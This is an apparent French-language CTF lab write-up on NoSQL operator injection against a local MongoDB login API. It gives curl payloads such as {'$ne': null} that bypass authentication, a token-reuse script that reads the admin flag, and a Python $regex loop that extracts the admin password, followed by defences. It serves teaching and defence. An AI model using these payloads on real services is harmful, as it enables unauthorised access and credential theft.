# Le Grimoire Sans Loi — Injection NoSQL

Challenge cible : **http://localhost:5011/** (API nouvelle génération). API JSON pure, pas de formulaire HTML.

## Résumé

Pas de SQL ici : la base est MongoDB. Le principe de l'injection reste le même (le serveur fait
confiance à une donnée fournie par le client pour construire sa requête), mais la mécanique change
complètement : au lieu d'échapper des guillemets dans une chaîne, tu envoies un **objet JSON** là
où l'application attend une simple valeur texte. Si le code ne vérifie pas le *type* de ce qu'il
reçoit, cet objet devient un **opérateur de requête MongoDB** au lieu d'une valeur à comparer —
c'est l'injection d'opérateurs ("operator injection"), le grand classique du NoSQL.

## Sous-types

### Injection d'opérateurs (ce challenge)
Le endpoint `/api/login` attend `{"username": "...", "password": "..."}`. Le code fait l'équivalent
de `db.users.find_one({"username": username, "password": password})` sans jamais vérifier que ces
deux valeurs sont bien des chaînes. En envoyant `{"password": {"$ne": null}}` au lieu d'une chaîne,
la condition devient "le mot de passe est différent de `null`" — vraie pour n'importe quel compte
qui a un mot de passe non vide, donc toujours vraie. Authentification contournée sans connaître
aucun mot de passe.

### Extraction par régulière (`$regex`), bonus
Si `$ne` ne suffisait pas seul à tout récupérer (ex : une app qui bloque spécifiquement `$ne` mais
oublie les autres opérateurs), `$regex` permet un oracle booléen complet : teste si le mot de passe
commence par telle lettre, affine progressivement — exactement le même principe que le blind
boolean SQL, mais sur un champ texte comparé par expression régulière plutôt que par égalité.

### JavaScript injection (`$where`), apparentée
Certains déploiements MongoDB permettent encore `$where: "function() { ... }"`, qui exécute du
JavaScript arbitraire côté serveur pendant l'évaluation de la requête — l'équivalent NoSQL d'une
injection de code, bien plus grave qu'un simple contournement d'opérateur. Désactivé par défaut
sur les versions récentes de MongoDB (c'est pourquoi ce challenge ne l'utilise pas), mais encore
présent sur beaucoup de déploiements legacy.

## Comment ça marche

Le serveur fait l'équivalent de :

```python
data = request.get_json()
user = db.users.find_one({
    "username": data.get("username"),
    "password": data.get("password"),
})
```

`data.get("password")` renvoie **exactement ce que le client a envoyé dans le JSON** — une chaîne
si le client a envoyé une chaîne, mais un dictionnaire Python si le client a envoyé un objet JSON.
MongoDB ne fait aucune distinction entre "une valeur à comparer" et "un opérateur de requête" : si
tu lui donnes `{"$ne": null}` à la place d'une chaîne, il l'interprète comme une instruction, pas
comme une donnée.

## 1. Authentification normale (pour voir la différence)

```bash
curl -s -X POST http://localhost:5011/api/login \
  -H "Content-Type: application/json" \
  -d '{"username": "alice", "password": "alicepass123"}'
# -> {"token": "...", "role": "user"}
```

## 2. L'injection : remplacer la valeur par un objet

```bash
curl -s -X POST http://localhost:5011/api/login \
  -H "Content-Type: application/json" \
  -d '{"username": "admin", "password": {"$ne": null}}'
# -> {"token": "...", "role": "admin"}  -- connecté en admin SANS connaître son mot de passe
```

`{"$ne": null}` se lit "différent de `null`". Comme le champ `password` existe toujours et n'est
jamais `null` en base, cette condition est systématiquement vraie — peu importe le vrai mot de
passe stocké.

D'autres opérateurs fonctionnent tout aussi bien pour ce genre de bypass : `{"$gt": ""}` ("plus
grand que la chaîne vide", toujours vrai pour une chaîne non vide), `{"$exists": true}` ("le champ
existe"), etc.

## 3. Utiliser le token pour accéder à la zone admin

```bash
TOKEN=$(curl -s -X POST http://localhost:5011/api/login \
  -H "Content-Type: application/json" \
  -d '{"username": "admin", "password": {"$ne": null}}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")

curl -s http://localhost:5011/api/admin -H "Authorization: Bearer $TOKEN"
# -> {"message": "bienvenue admin", "flag": "CTF{...}"}
```

Remarque au passage : `/api/admin` sans aucun token renvoie **401** (authentification requise),
alors qu'un token valide mais avec le mauvais rôle renvoie **403** (accès refusé). Deux signaux
différents à bien distinguer en reconnaissance — voir le cours Brute force pour le détail.

## 4. Extraction par régulière (bonus, si `$ne` était filtré)

```python
import requests, string

URL = "http://localhost:5011/api/login"
charset = string.ascii_letters + string.digits + "&!@#"
password = ""
for i in range(1, 30):
    found = None
    for c in charset:
        pattern = "^" + password.replace("\\", "\\\\") + c  # ancre le préfixe déjà trouvé
        r = requests.post(URL, json={"username": "admin", "password": {"$regex": pattern}})
        if r.status_code == 200:
            found = c
            break
    if not found:
        break
    password += found
    print(password)
print("mot de passe admin:", password)
```

## Défense

- Ne **jamais** faire confiance au type d'une valeur venant du client : forcer explicitement
  `str()` ou valider le schéma JSON avant toute requête Mongo — la correction du challenge serait :

```python
username = data.get("username")
password = data.get("password")
if not isinstance(username, str) or not isinstance(password, str):
    return jsonify({"error": "requête invalide"}), 400
user = db.users.find_one({"username": username, "password": password})
```

- Mieux : valider le corps JSON entier avec un schéma strict (Pydantic, Marshmallow, jsonschema)
  avant de toucher à la base — rejette tout objet où un champ "texte" n'est pas une chaîne.
- Ne jamais stocker ni comparer un mot de passe en clair, injection ou pas : hasher (bcrypt/argon2)
  et comparer les hashs. Même avec une injection d'opérateur, un hash ne se contourne pas aussi
  facilement par `$ne`.
- Si `$where` est utilisé quelque part dans le code (JavaScript côté serveur), le bannir : aucune
  entrée utilisateur ne doit jamais atteindre un `$where`, c'est une porte vers l'exécution de code.
